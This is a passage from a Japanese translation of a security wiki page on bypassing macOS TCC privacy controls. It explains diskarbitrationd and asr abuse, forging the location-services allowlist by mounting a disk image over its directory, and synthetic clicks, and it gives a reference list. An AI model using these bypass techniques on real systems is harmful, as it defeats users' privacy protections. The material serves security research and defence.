[元の解説記事](https://www.kandji.io/blog/macos-audit-story-part2)で説明されているように、このCVEは`diskarbitrationd`を悪用しました。<sup>[[16]](#references)</sup>

公開されている`DiskArbitration`フレームワークの`DADiskMountWithArgumentsCommon`関数がセキュリティチェックを実行していました。しかし、`diskarbitrationd`を直接呼び出すことでこれを回避でき、その結果、パス内の`../`要素やシンボリックリンクを使用できました。

これにより、攻撃者は`diskarbitrationd`の`com.apple.private.security.storage-exempt.heritable`エンタイトルメントを利用して、TCCデータベースを上書きするなど、任意の場所にマウントできました。

### <span class="translation-source-anchor" id="asr"></span>自動音声認識

**`/usr/sbin/asr`** ツールを使うと、ディスク全体をコピーして別の場所にマウントし、TCCの保護を回避できました。

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - 位置情報サービス

位置情報サービスは、他のサービスのようにTCCデータベースに**保存されていません**。独自の許可リストを保持する`locationd`によって管理されています。許可リストは次の場所にあります：**`/var/db/locationd/clients.plist`**<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

各エントリはクライアント（バンドルIDまたは実行ファイルのパス）をキーとし、`Authorized`、`BundleId`、`Executable`、`Registered`などのフィールドを持ちます。<sup>[[4]](#references)</sup>

`clients.plist`ファイル自体はSandbox/TCCによって保護されており、root権限でも編集できません。しかし、**`/var/db/locationd/`ディレクトリはマウントから保護されていませんでした**。そのため、root権限で実行する攻撃者は、独自の`clients.plist`（自身のバイナリに`Authorized`を設定したもの）を含むディスクイメージを作成し、それをディレクトリにマウントしてから`locationd`を再起動することで、偽造した許可リストを有効にできました。<sup>[[3]](#references)</sup>

> [!TIP]
> これは前述の`hdiutil`/`mount`を使ったTCC回避と同じ手口です。保護されているのは*ファイル*であり、そのファイルが置かれている*ディレクトリ*は保護されていないため、ファイルではなくディレクトリ全体を置き換えます。

## <span class="translation-source-anchor" id="by-startup-apps"></span>スタートアップアプリ経由


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>grep経由

ファイルが、メールアドレス、電話番号、メッセージなどの機密情報を保護されていない場所に保存しているケースがいくつかあります（Appleではこれを脆弱性とみなします）。

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>合成クリック

これはもう機能しませんが、[**以前は機能していました**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**：**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

[**CoreGraphicsイベント**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)を使う別の方法：<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [CVE-2020–9934：macOSのTransparency, Consent, and Control（TCC）フレームワークの回避](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [macOSのTCCによるユーザープライバシー保護を、偶然と意図的な手法で回避](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - TCCの位置情報サービス回避（元の報告）](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [世界のどこにいるのか、カルメン・サンディエゴ：macOSの位置情報サービスを悪用する](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131：TCCの回避によりiCloudからデータを窃取](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c`（SQLITE_ENABLE_SQLLOG環境変数）](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - DYLD環境変数を許可するエンタイトルメント](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - 公証：強化されたランタイム](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [XCSSETマルウェアでゼロデイのTCC回避が発見される](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0：「Macで起きたことは、AppleのiCloudに残るのか？!」- Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [新たなmacOSの脆弱性「powerdir」により、ユーザーデータへの不正アクセスが可能になるおそれ](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [ホームディレクトリを変更してTCCを回避（CVE-2020-27937）](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [音楽を再生してTCCを回避する、別名CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [（Fire）foxを盗む方法](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - macOSでTelegramを使ってTCCを回避する](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Appleの脆弱性を掘り起こす：diskarbitrationdとstoragekitdの監査 パート2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0：合成クリックとCoreGraphicsイベントタップ](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - 概念実証](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - OS Xで環境変数を設定する](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771：mount_apfsによるTCC回避と権限昇格](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808：TCCデータベースへのマウントによるTCC回避](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [macOSのプライバシー保護機能を回避する20以上の方法](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [TCCに対する圧勝 - MacOSのプライバシー保護機能を回避する新たな20以上の方法](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [SpotlightからApple Intelligenceへ — 0dayを悪用し、macOS AIを支えるデータを盗み出す](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
